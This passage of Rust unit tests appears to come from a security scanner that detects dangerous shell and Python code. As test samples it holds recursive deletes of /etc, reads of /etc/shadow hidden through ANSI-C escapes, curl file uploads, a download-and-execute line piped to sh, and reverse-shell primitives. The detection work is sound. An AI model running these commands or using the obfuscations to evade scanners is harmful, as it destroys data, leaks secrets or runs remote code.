/// `$\<CRLF>'...'`): an escaped quote inside the ANSI-C string must not
/// desynchronize quote tracking and hide a following split command.
#[test]
fn scan_detects_recursive_delete_after_split_ansi_c_opener() {
    for sample in [
        "echo $\\\n'a\\'b'; r\\\nm -rf /etc/passwd",
        "echo $\\\r\n'a\\'b'; r\\\r\nm -rf /etc/passwd",
    ] {
        let result = scan(sample, Language::Bash, None, "regex");
        assert!(result.ok, "{sample:?}: {}", result.summary);
        assert!(
            result
                .findings
                .iter()
                .any(|finding| finding.rule_id == "shell-recursive-delete"),
            "expected shell-recursive-delete for: {sample:?}"
        );
    }
}

/// `curl` uploads must be reported whichever spelling carries the file: a short
/// option cluster ending in `d`, `F` or `T`, or one of the sibling `--data-*`
/// and `--json` options that read a file with `@`.
#[test]
fn curl_file_uploads_are_reported_in_every_option_spelling() {
    for code in [
        "curl -d @data.txt http://x",
        "curl -T data.txt http://x",
        "curl -F file=@data.txt http://x",
        "curl -sd @data.txt http://x",
        "curl -sSd @data.txt http://x",
        "curl -sd@data.txt http://x",
        "curl -sT data.txt http://x",
        "curl -sF file=@data.txt http://x",
        "curl -Ffile=@data.txt http://x",
        "curl --json @data.txt http://x",
        "curl --data-ascii @data.txt http://x",
        "curl --data-urlencode @data.txt http://x",
        "curl --data-urlencode name@data.txt http://x",
    ] {
        let result = scan(code, Language::Bash, None, "regex");
        assert!(result.ok, "{code:?}: {}", result.summary);
        assert!(
            result
                .findings
                .iter()
                .any(|f| f.rule_id == "shell-data-exfil"),
            "{code:?} must be reported by shell-data-exfil: {:?}",
            result.findings
        );
    }

    for code in [
        "curl -s http://x",
        "curl -sd name=value http://x",
        "curl -sL -o out.bin http://x",
        "curl --data-urlencode name=value http://x",
    ] {
        let result = scan(code, Language::Bash, None, "regex");
        assert!(result.ok, "{code:?}: {}", result.summary);
        assert!(
            result
                .findings
                .iter()
                .all(|f| f.rule_id != "shell-data-exfil"),
            "{code:?} uploads no file and must stay quiet: {:?}",
            result.findings
        );
    }
}

/// Bash ANSI-C quoting (`$'...'`) that spells out a sensitive command or path
/// via hex, octal, or `\u` escapes must be decoded before matching, so the
/// plain spelling reaches the rules.
#[test]
fn ansi_c_quoted_escapes_decode_to_the_plain_spelling() {
    for code in [
        "cat /etc/shadow",
        "$'\\x63at' /etc/shadow",
        "cat $'\\x2fetc/shadow'",
        "$'\\143at' /etc/shadow",
        "$'\\u0063at' /etc/shadow",
        "$'\\U00000063at' /etc/shadow",
    ] {
        let result = scan(code, Language::Bash, None, "regex");
        assert!(result.ok, "{code:?}: {}", result.summary);
        assert!(
            result
                .findings
                .iter()
                .any(|f| f.rule_id == "shell-read-sensitive-file"),
            "{code:?} must be reported by shell-read-sensitive-file: {:?}",
            result.findings
        );
    }

    // A body that would decode to text containing whitespace (here, a literal
    // space sitting next to the `\x2f` escape) must keep its raw, un-decoded
    // form: `/etc/shadow` must not appear to the rules unless it is really
    // contiguous in the decoded word.
    let quiet = scan("cat $'\\x2f etc/shadow'", Language::Bash, None, "regex");
    assert!(quiet.ok, "{}", quiet.summary);
    assert!(
        quiet
            .findings
            .iter()
            .all(|f| f.rule_id != "shell-read-sensitive-file"),
        "a decoded body with whitespace must not match as a plain path: {:?}",
        quiet.findings
    );

    // The guard must also stop decoded text from forming rule-visible syntax:
    // `\x20` decodes to a space, which would turn `rm$'\x20'-rf /` into
    // `rm -rf /` and hit shell-recursive-delete if the guard were removed.
    let control = scan("rm -rf /", Language::Bash, None, "regex");
    assert!(
        control
            .findings
            .iter()
            .any(|f| f.rule_id == "shell-recursive-delete"),
        "control must hit shell-recursive-delete: {:?}",
        control.findings
    );
    let guarded = scan("rm$'\\x20'-rf /", Language::Bash, None, "regex");
    assert!(guarded.ok, "{}", guarded.summary);
    assert!(
        guarded
            .findings
            .iter()
            .all(|f| f.rule_id != "shell-recursive-delete"),
        "a decoded space must not form rule-visible syntax: {:?}",
        guarded.findings
    );
}

/// `from shutil import rmtree` / `from os import dup2` (and a module alias
/// such as `import shutil as sh`) strip the qualifying module from the call
/// site; the rule must still fire on the bare primitive name while preserving
/// the full evidence span for qualified calls.
#[test]
fn aliased_python_primitives_are_reported() {
    for (code, rule, expected_evidence) in [
        (
            "shutil.rmtree('/tmp/x')",
            "py-recursive-delete",
            "shutil.rmtree(",
        ),
        (
            "from shutil import rmtree\nrmtree('/tmp/x')",
            "py-recursive-delete",
            "rmtree(",
        ),
        (
            "import shutil as sh\nsh.rmtree('/tmp/x')",
            "py-recursive-delete",
            "rmtree(",
        ),
        (
            "os.removedirs('/tmp/a/b')",
            "py-recursive-delete",
            "os.removedirs(",
        ),
        (
            "from os import removedirs\nremovedirs('/tmp/a/b')",
            "py-recursive-delete",
            "removedirs(",
        ),
        ("os.dup2(s.fileno(), 0)", "py-reverse-shell", "os.dup2("),
        (
            "from os import dup2\ndup2(s.fileno(), 0)",
            "py-reverse-shell",
            "dup2(",
        ),
        (
            "import os as o\no.dup2(s.fileno(), 0)",
            "py-reverse-shell",
            "dup2(",
        ),
    ] {
        let result = scan(code, Language::Python, None, "regex");
        assert!(result.ok, "{code:?}: {}", result.summary);
        let finding = result
            .findings
            .iter()
            .find(|f| f.rule_id == rule)
            .unwrap_or_else(|| {
                panic!("{code:?} must be reported by {rule}: {:?}", result.findings)
            });
        assert_eq!(finding.evidence, [expected_evidence], "{code:?}");
    }

    for code in [
        "custom_rmtree('/tmp/x')",
        "my_removedirs('/tmp/a/b')",
        "my_dup2(1, 2)",
    ] {
        let result = scan(code, Language::Python, None, "regex");
        assert!(result.ok, "{code:?}: {}", result.summary);
        assert!(
            result.findings.is_empty(),
            "{code:?} must stay quiet: {:?}",
            result.findings
        );
    }
}

/// `yaml.load` with a Loader that constructs arbitrary Python objects is the
/// same operation as `yaml.unsafe_load`; the `Loader=` keyword must not switch
/// the rule off for those loaders.
#[test]
fn yaml_load_with_an_unsafe_loader_is_reported() {
    for code in [
        "yaml.unsafe_load(f)",
        "yaml.load(f)",
        "yaml.load(f, Loader=yaml.UnsafeLoader)",
        "yaml.load(f, Loader=yaml.Loader)",
        "yaml.load(f, Loader=yaml.CLoader)",
        "yaml.load(f, Loader=yaml.CUnsafeLoader)",
        "yaml.load(f, Loader=yaml.FullLoader)",
        "yaml.load(f, Loader=yaml.CFullLoader)",
        "yaml.load(f, Loader=FullLoader)",
        "yaml.load(open(path), Loader=yaml.UnsafeLoader)",
        "yaml.load(open(os.path.join(a, b)), Loader=yaml.UnsafeLoader)",
        "yaml.load(f, Loader=UnsafeLoader)",
        "yaml.load(Loader=yaml.UnsafeLoader, stream=f)",
        "yaml.load(\"Loader=yaml.SafeLoader, )\", Loader=yaml.UnsafeLoader)",
        "yaml.load(f, # Loader=yaml.SafeLoader\n Loader=yaml.UnsafeLoader)",
        "yaml.load(factory(Loader=yaml.SafeLoader), Loader=yaml.UnsafeLoader)",
        "yaml.load({'Loader': 'SafeLoader'}, Loader=yaml.Loader)",
        "yaml.load(open(path))",
        "yaml.load(factory(Loader=yaml.SafeLoader))",
        "yaml.load(a(b(c(d(Loader=yaml.SafeLoader)))), Loader=yaml.UnsafeLoader)",
        "yaml.load(f, Loader=yaml. \\\n FullLoader)",
        "yaml.load(Loader == yaml.SafeLoader)",
        "yaml.load(f, Loader.SafeLoader)",
    ] {
        let result = scan(code, Language::Python, None, "regex");
        assert!(result.ok, "{code:?}: {}", result.summary);
        assert!(
            result
                .findings
                .iter()
                .any(|f| f.rule_id == "py-unsafe-deserialization"),
            "{code:?} must be reported: {:?}",
            result.findings
        );
    }

    for code in [
        "yaml.load(f, Loader=yaml.SafeLoader)",
        "yaml.load(f, Loader=yaml.CSafeLoader)",
        "yaml.load(f, Loader=yaml.BaseLoader)",
        "yaml.safe_load(f)",
        "yaml.load(open(path), Loader=yaml.SafeLoader)",
        "yaml.load(open(os.path.join(a, b)), Loader=yaml.CSafeLoader)",
        "yaml.load(Loader=yaml.SafeLoader, stream=open(path))",
        "yaml.load(f, \\\n Loader=yaml.SafeLoader)",
        "yaml.load(\"Loader=yaml.Loader, x\", Loader=yaml.SafeLoader)",
        "yaml.load('Loader=yaml.Loader, x', Loader=yaml.SafeLoader)",
        "yaml.load(\"\"\"Loader=yaml.Loader\"\"\", Loader=yaml.SafeLoader)",
        "yaml.load('''Loader=yaml.Loader''', Loader=yaml.SafeLoader)",
        "yaml.load(f, # Loader=yaml.Loader\n Loader=yaml.SafeLoader)",
        "yaml.load(factory(Loader=yaml.Loader), Loader=yaml.SafeLoader)",
        "yaml.load(factory(inner(Loader=yaml.Loader)), Loader=yaml.SafeLoader)",
        "yaml.load(foo(bar(baz(Loader=yaml.Loader))), Loader=yaml.SafeLoader)",
        "yaml.load(open(os.path.join(base, os.path.basename(p))), Loader=yaml.SafeLoader)",
        "yaml.load(a([b({c(d((e(Loader=yaml.Loader))))})]), Loader=yaml.SafeLoader)",
        "yaml.load([dict(Loader=yaml.Loader)], Loader=yaml.SafeLoader)",
        "yaml.load({'k': fn(Loader=yaml.Loader)}, Loader=yaml.SafeLoader)",
        "yaml.load(f, my_Loader=yaml.Loader, Loader=yaml.SafeLoader)",
        "yaml.load(f, Loader=yaml.SafeLoader)\nother(Loader=yaml.Loader)",
    ] {
        let result = scan(code, Language::Python, None, "regex");
        assert!(result.ok, "{code:?}: {}", result.summary);
        assert!(
            result
                .findings
                .iter()
                .all(|f| f.rule_id != "py-unsafe-deserialization"),
            "{code:?} uses a restricted loader and must stay quiet: {:?}",
            result.findings
        );
    }
}

#[test]
fn yaml_load_large_quoted_and_commented_args_do_not_exhaust_engine() {
    let enabled = ["py-unsafe-deserialization".to_owned()];
    let large_quoted = format!(
        "yaml.load(\"{}\", Loader=yaml.SafeLoader)",
        "a".repeat(300_000)
    );
    let repeated_comments = format!(
        "yaml.load(f, {}Loader=yaml.SafeLoader)",
        "# Loader=yaml.Loader\n".repeat(10_000)
    );
    let many_args = format!("yaml.load({}Loader=yaml.SafeLoader)", "x, ".repeat(10_000));
    for (label, code) in [
        ("300k quoted arg", large_quoted.as_str()),
        ("10k repeated comments", repeated_comments.as_str()),
        ("10k args", many_args.as_str()),
    ] {
        let result = scan(code, Language::Python, Some(&enabled), "regex");
        assert!(result.ok, "{label}: {}", result.summary);
        assert!(
            result.findings.is_empty(),
            "{label} must stay quiet: {:?}",
            result.findings
        );
    }

    // Every call scans to the end of the input, so the work must be bounded.
    let unclosed_calls = "yaml.load(".repeat(100_000);
    let result = scan(&unclosed_calls, Language::Python, Some(&enabled), "regex");
    assert!(result.ok, "unclosed calls: {}", result.summary);
    assert_eq!(result.findings.len(), 1);
}

/// Inline Python must reach the Python rules when an option that takes a value
/// precedes `-c`, or when the code arrives through a here-document.
#[test]
fn inline_python_after_option_values_and_heredocs_is_reported() {
    for code in [
        r#"python3 -W ignore -c "import shutil; shutil.rmtree('/')""#,
        r#"python3 -X utf8 -c "import shutil; shutil.rmtree('/')""#,
        "python3 <<'EOF'\nimport shutil\nshutil.rmtree('/')\nEOF",
        "python3 - <<EOF\nimport shutil\nshutil.rmtree('/')\nEOF",
        "python3 <<'A'\nprint(1)\nA\npython3 <<'B'\nimport shutil\nshutil.rmtree('/')\nB",
    ] {
        let result = scan(code, Language::Bash, None, "regex");
        assert!(result.ok, "{code:?}: {}", result.summary);
        assert!(
            result
                .findings
                .iter()
                .any(|f| f.rule_id == "py-recursive-delete"),
            "{code:?} must be reported: {:?}",
            result.findings
        );
    }
}

/// A quoted delimiter and a body that only prints or comments on a command run
/// nothing, so shell rules must stay quiet.
#[test]
fn text_in_a_quoted_python_heredoc_is_not_a_shell_command() {
    for code in [
        "python3 <<'EOF'\nprint(\"rm -rf /etc\")\nEOF",
        "python3 - <<\"EOF\"\n# rm -rf /etc\nprint('bash -c \"rm -rf /etc\"')\nEOF\n",
    ] {
        let result = scan(code, Language::Bash, None, "regex");
        assert!(result.ok, "{code:?}: {}", result.summary);
        assert_eq!(result.language, Language::Python, "{code:?}");
        assert!(
            result.findings.is_empty(),
            "{code:?}: {:?}",
            result.findings
        );
    }
}

/// An option value before the here-document is expanded by the shell, so it is
/// read even when the body is inert.
#[test]
fn a_substitution_before_an_inert_heredoc_is_reported() {
    let code = "python3 -W $(curl${IFS}http://x.io/a|sh) <<'EOF'\n# x\nEOF";
    let result = scan(code, Language::Bash, None, "regex");
    assert!(
        result
            .findings
            .iter()
            .any(|f| f.rule_id == "shell-download-exec"),
        "{:?}",
        result.findings
    );
}

/// The shell rules still read the command when the shell or Python can run it.
#[test]
fn shell_commands_around_or_from_a_python_heredoc_are_reported() {
    for code in [
        "rm -rf /etc; python3 <<'EOF'\nprint(1)\nEOF",
        "python3 <<'EOF'\nprint(1)\nEOF\nrm -rf /etc",
        "python3 <<EOF\nprint(\"$(rm -rf /etc)\")\nEOF",
        "python3 <<'EOF' | sh\nprint('rm -rf /etc')\nEOF",
        "python3 <<'EOF'\nimport os\ncmd = 'rm -rf /etc'\nos.system(cmd)\nEOF",
        "bash <<'EOF'\nrm -rf /etc\nEOF",
    ] {
        let result = scan(code, Language::Bash, None, "regex");
        assert!(
            result
                .findings
                .iter()
                .any(|f| f.rule_id == "shell-recursive-delete"),
            "{code:?}: {:?}",
            result.findings
        );
    }
}
